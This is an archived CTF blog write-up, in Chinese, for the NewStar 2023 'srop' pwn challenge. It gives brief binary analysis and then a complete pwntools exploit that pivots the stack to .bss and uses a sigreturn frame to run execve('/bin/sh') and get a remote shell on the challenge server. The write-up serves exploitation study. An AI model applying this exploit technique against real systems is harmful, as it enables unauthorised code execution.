---
title: newstar2023 week3 - srop
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/13/W3_srop
published_at: '2023-10-13'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- srop
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:b437e4a9b1c1ec027871084e24fd7ae5a29cff3bb30db13d017109895aade613
---

> **原文标题**：newstar2023 week3 - srop
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/13/W3_srop>
> **发布日期**：2023-10-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

NX on, PIE off, Canary off, RELRO full
ghidra分析为64位程序

## 解题思路

思路和上一题类似，先进行栈迁移，方便控制地址，然后srop

这题没有syscall，只有syscall函数，所以要注意rsp+8要可用；并且rdi是rax等

srop可以用pwntools里的工具快速生成，主要是要多次利用sigreturn改变rip，
从而控制程序走向，具体的流程可以在ctf-wiki中学习

## EXPLOIT

```iseeu
from pwn import *
sh = remote('node4.buuoj.cn', 26073)
elf = ELF('srop')

syscall = elf.plt['syscall'] # here syscall is a libc function
main = elf.symbols['main']
popRdiAddr = 0x401203
retAddr = 0x401144
bssHigh = 0x404800

# payload 1, stack pivot to bss and read again
sh.send(b'0'*0x30 + p64(bssHigh) + p64(0x401171) + b'0'*(0x300-0x40))
sh.recv(0x30) # skip all write content

context.arch = 'amd64'
shellFrame = SigreturnFrame()
shellFrame.rdi = constants.SYS_execve
shellFrame.rsi = bssHigh - 0x30 # /bin/sh addr
shellFrame.rdx = 0
shellFrame.rcx = 0
shellFrame.rsp = bssHigh
shellFrame.rip = syscall

# payload 2, write /bin/sh to bss and invoke sigreturn to do execve
sh.sendline(b'/bin/sh\0' + b'0'*0x30 + p64(popRdiAddr) + p64(15) + p64(syscall) + bytes(shellFrame))
sh.interactive()
```

Done.
